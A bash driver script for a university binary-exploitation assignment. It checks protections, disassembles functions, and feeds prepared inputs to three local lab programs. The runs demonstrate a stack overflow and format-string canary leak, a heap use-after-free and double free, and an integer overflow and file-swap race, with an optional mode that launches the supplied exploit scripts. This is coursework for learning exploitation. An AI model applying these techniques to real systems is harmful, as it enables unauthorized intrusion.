#!/usr/bin/env bash
# One-shot discovery run for COMP3355 Assignment 2.
#
#   bash bug_hunt/scripts/run_checks.sh           # discovery steps only
#   bash bug_hunt/scripts/run_checks.sh --full    # + the supplied exploit.py files
#
# Every binary is executed with cwd = its task directory, because the programs
# open ./flag.txt and ./profile.dat with relative paths.
set -u

HERE=$(cd -- "$(dirname -- "$0")" && pwd)
KIT=$(cd -- "$HERE/.." && pwd)
ASSIGN=$(cd -- "$KIT/../assignment" && pwd) || { echo "[-] no assignment/ next to bug_hunt/"; exit 1; }

T1=$ASSIGN/task1_secureAI_mathoracle
T2=$ASSIGN/task2_mindvault_memory_clinic
T3=$ASSIGN/task3_secure_casino
IN=$KIT/inputs

# Every casino run rewrites profile.dat; keep the original so the tree stays clean.
PROFILE_BAK=$(mktemp /tmp/profile.dat.XXXXXX)
HAVE_BAK=0
cp -p "$T3/profile.dat" "$PROFILE_BAK" 2>/dev/null && HAVE_BAK=1

FULL=0
[ "${1:-}" = "--full" ] && FULL=1

step() { printf '\n\033[1;34m=== %s ===\033[0m\n' "$*"; }
note() { printf '\033[2m    %s\033[0m\n' "$*"; }
have() { command -v "$1" >/dev/null 2>&1; }
checksec() {  # $1 = task dir, $2 = binary
    ( cd "$1" && python3 -c 'import sys
from pwn import ELF
e = ELF(sys.argv[1], checksec=False)
print(f"    PIE={e.pie}  NX={e.nx}  Canary={e.canary}  RELRO={e.relro}")' "$2" )
}

step "0. toolchain"
printf '    arch   : %s\n' "$(uname -m)"
printf '    python : %s\n' "$(python3 -c 'import sys; print(sys.version.split()[0])')"
python3 -c 'import pwn' 2>/dev/null && echo "    pwntools: ok" || echo "    pwntools: MISSING (pip install pwntools)"
have gdb && echo "    gdb    : $(gdb --version | head -1)" || echo "    gdb    : missing (only the manual steps need it)"
have objdump && echo "    objdump: ok" || echo "    objdump: missing (binutils)"
if [ "$(uname -m)" != "x86_64" ]; then
    echo "    [!] these binaries are x86-64; use an x86-64 machine or qemu-user"
fi

# ---------------------------------------------------------------- Task 1
step "1.1 Task 1 - protections and symbols"
checksec "$T1" ./mathoracle
( cd "$T1" && nm mathoracle | grep -E ' (main|chat|feedback|fermat|banner)$' )
note "fermat is never called by main -> that is the function to land on"

step "1.2 Task 1 - disassembly of the two over-reads"
( cd "$T1" && objdump -d --no-show-raw-insn mathoracle \
    | sed -n '/<chat>:/,/^$/p' | grep -E 'sub .*0x1b0|0x28,%rax|-0x1b0|-0x1a0|-0x190|-0x110|\$0x20,%edx|\$0x160,%edx|call.*read@plt' )
note "0x20 bytes into name[16] and 0x160 bytes into content[256]"

step "1.3 Task 1 bug 1 - name overflow zeroes balance"
( cd "$T1" && ./mathoracle < "$IN/task1/name_zero.bin" | grep -E 'Your name|Your balance|only leave feedback' )
note "expected: 'Your balance: 0' and the 'only leave feedback' branch"

step "1.4 Task 1 - struct layout in GDB (batch)"
if have gdb; then
    sed "s|@INPUT@|$IN/task1/gdb_probe.bin|" "$HERE/task1_layout.gdb" > /tmp/t1_layout.gdb
    ( cd "$T1" && gdb -q -batch -x /tmp/t1_layout.gdb ./mathoracle 2>&1 | grep -vE '^(warning|Reading)' )
    note "expected: 16x 0x41, then 00 00 00 00 (balance), canary at rbp-0x8, 0x108 bytes from content"
else
    note "skipped (no gdb)"
fi

step "1.5 Task 1 bug 2 - format string leak"
( cd "$T1" && python3 "$HERE/task1_probe_fmt.py" )
note "expected: %65\$p ends in 00 (canary), %67\$p is a 0x55.. code address"

step "1.6 Task 1 - full chain (supplied exploit)"
if [ "$FULL" = 1 ]; then
    ( cd "$T1" && python3 exploit.py )
else
    note "rerun with --full, or: cd $T1 && python3 exploit.py"
fi

# ---------------------------------------------------------------- Task 2
step "2.1 Task 2 - protections"
checksec "$T2" ./mindvault

step "2.2 Task 2 - normal use"
( cd "$T2" && ./mindvault < "$IN/task2/normal.txt" | tr -d '\000' \
    | grep -aE 'Stored as memory|hello|forgets everything' )

step "2.3 Task 2 bug 1 - read a freed note (UAF)"
( cd "$T2" && ./mindvault < "$IN/task2/uaf.txt" | cat -v | tail -3 | cut -c1-160 )
note "expected: heap bytes instead of an empty note; dump capped at 512 bytes"

step "2.4 Task 2 bug 2 - delete the same note twice"
( cd "$T2" && ./mindvault < "$IN/task2/double_free.txt" 2>&1 | tail -2 )
note "expected: free(): double free detected in tcache 2"

step "2.5 Task 2 bug 3 - dangling dump reaches the classified secret"
( cd "$T2" && ./mindvault < "$IN/task2/attack.txt" | grep -a "TOP SECRET" ) \
    || echo "    [!] no leak: heap layout differs on this glibc, use the exploit.py search"

step "2.6 Task 2 - heap state in GDB (batch)"
if have gdb; then
    sed "s|@INPUT@|$IN/task2/heap_cmds.txt|" "$HERE/task2_heap.gdb" > /tmp/t2_heap.gdb
    ( cd "$T2" && gdb -q -batch -x /tmp/t2_heap.gdb ./mindvault 2>&1 | grep -vE '^(warning|Reading)' )
    note "expected: mem[1] non-NULL after delete; *(long*)mem[1] is the encoded fd"
else
    note "skipped (no gdb)"
fi

step "2.7 Task 2 - full chain (supplied exploit)"
if [ "$FULL" = 1 ]; then
    ( cd "$T2" && python3 exploit.py )
else
    note "rerun with --full, or: cd $T2 && python3 exploit.py"
fi

# ---------------------------------------------------------------- Task 3
step "3.1 Task 3 - protections and the multiply"
checksec "$T3" ./casino
( cd "$T3" && objdump -d --no-show-raw-insn casino \
    | sed -n '/<shop>:/,/^$/p' | grep -E -B2 -A3 'imul' )
note "expected: imul %edx,%eax then a signed jle against g_balance"

step "3.2 Task 3 bug 1 - ordinary purchase is refused"
( cd "$T3" && ./casino < "$IN/task3/normal_fail.txt" | grep -E 'Not enough|You bought' )
note "expected: Not enough cash."

step "3.3 Task 3 bug 1 - same purchase with qty 4995 wraps negative"
( cd "$T3" && ./casino < "$IN/task3/overflow.txt" | grep -E 'You bought|Not enough' )
note "expected: You bought 4995x Office Supplies for \$-2147117296. Cash: \$2147117396"

step "3.4 Task 3 - brute-force the usable quantities"
python3 "$HERE/task3_find_qty.py"

step "3.5 Task 3 - vault is closed without a key"
( cd "$T3" && ./casino < "$IN/task3/vault_denied.txt" | grep -E 'door ignores|VAULT OPEN' )

step "3.6 Task 3 bug 2 - a forged profile written before reload is rejected"
( cd "$T3" && python3 "$HERE/task3_invalid_sig.py" )
note "expected: Invalid signature. Nice try."

step "3.7 Task 3 bug 2 - measure the 300 ms check-then-use window"
( cd "$T3" && python3 "$HERE/task3_reload_timing.py" )

step "3.8 Task 3 bug 2 - swap profile.dat after 'Signature OK'"
( cd "$T3" && python3 "$HERE/task3_toctou.py" )
note "expected: key=1 badge=999999999 loaded from the unverified file"

step "3.9 Task 3 - full chain (supplied exploit)"
if [ "$FULL" = 1 ]; then
    ( cd "$T3" && python3 exploit.py )
else
    note "rerun with --full, or: cd $T3 && python3 exploit.py"
fi

step "done"
if [ "$HAVE_BAK" = 1 ]; then
    cp -p "$PROFILE_BAK" "$T3/profile.dat"
    note "profile.dat restored to its contents from before this run"
else
    note "no profile.dat backup was needed"
fi
rm -f "$PROFILE_BAK"
